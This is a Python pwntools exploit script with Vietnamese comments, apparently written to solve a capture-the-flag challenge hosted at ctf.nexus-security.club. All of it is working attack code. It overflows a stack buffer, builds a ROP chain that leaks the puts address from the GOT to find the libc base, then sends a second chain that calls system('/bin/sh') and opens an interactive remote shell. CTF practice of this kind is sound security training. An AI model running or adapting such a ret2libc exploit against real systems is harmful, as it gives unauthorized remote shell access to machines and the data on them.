from pwn import *
import sys

# --- Cấu hình Ban đầu ---
context.arch = 'amd64'
context.endian = 'little'
# context.log_level = 'debug' 

# --- Thông tin Kết nối ---
HOST = 'ctf.nexus-security.club'
PORT = 2711

# --- Thông số Khai thác Đã Xác định ---
OFFSET = 72          
POP_RDI = 0x40114a   
PUTS_PLT = 0x401030
VULN_ADDR = 0x4011b0 
PUTS_GOT = 0x404000 
RET_GADGET = 0x401016 # <--- GADGET ĐÃ TÌM THẤY MỚI

# --- Thư viện Libc ---
try:
    # Cần đảm bảo file Libc này khớp với server!
    libc = ELF('/lib/x86_64-linux-gnu/libc.so.6') 
except:
    log.error("Vui lòng đảm bảo đường dẫn file libc đúng.")
    sys.exit(1)


def exploit():
    log.info(f"Kết nối tới {HOST}:{PORT}")
    r = remote(HOST, PORT)

    # --- Giai đoạn 1: Leak Libc Address ---
    r.recvuntil(b"Enter your data:")

    log.info("Xây dựng ROP Chain Stage 1 (Leak Libc)")
    rop_leak = b''
    rop_leak += p64(POP_RDI)      
    rop_leak += p64(PUTS_GOT)     
    rop_leak += p64(PUTS_PLT)     
    rop_leak += p64(VULN_ADDR)    # Quay lại vuln

    payload1 = b'A' * OFFSET + rop_leak
    r.sendline(payload1)
    
    r.recvline() # Đọc dòng thừa
    
    # Nhận địa chỉ puts thực tế
    leak = r.recvuntil(b"\n").strip().ljust(8, b'\x00')
    actual_puts_addr = u64(leak)
    
    # Tính toán Libc Base
    libc.address = actual_puts_addr - libc.symbols['puts']
    SYSTEM_ADDR = libc.symbols['system']
    BIN_SH_ADDR = next(libc.search(b'/bin/sh')) 
    
    log.success(f"Địa chỉ puts thực tế: {hex(actual_puts_addr)}")
    log.success(f"Libc Base Address: {hex(libc.address)}")
    log.success(f"system() Address: {hex(SYSTEM_ADDR)}")
    log.success(f"'/bin/sh' Address: {hex(BIN_SH_ADDR)}")


    # --- Giai đoạn 2: Gọi system("/bin/sh") (Đã sửa lỗi căn chỉnh) ---
    
    log.info("Xây dựng ROP Chain Stage 2 (Shell Đã Sửa Lỗi Căn Chỉnh)")
    
    rop_shell = b''
    rop_shell += p64(RET_GADGET)   # <--- ĐIỀU CHỈNH STACK 16-byte
    rop_shell += p64(POP_RDI)      
    rop_shell += p64(BIN_SH_ADDR)  
    rop_shell += p64(SYSTEM_ADDR)  

    payload2 = b'A' * OFFSET + rop_shell
    
    r.sendline(payload2)
    log.success("Đã gửi Payload 2. Shell ổn định!")

    # Chuyển sang chế độ tương tác để nhập lệnh (ls, cat flag.txt)
    r.interactive()

# --- Thực thi Code ---
if __name__ == "__main__":
    exploit()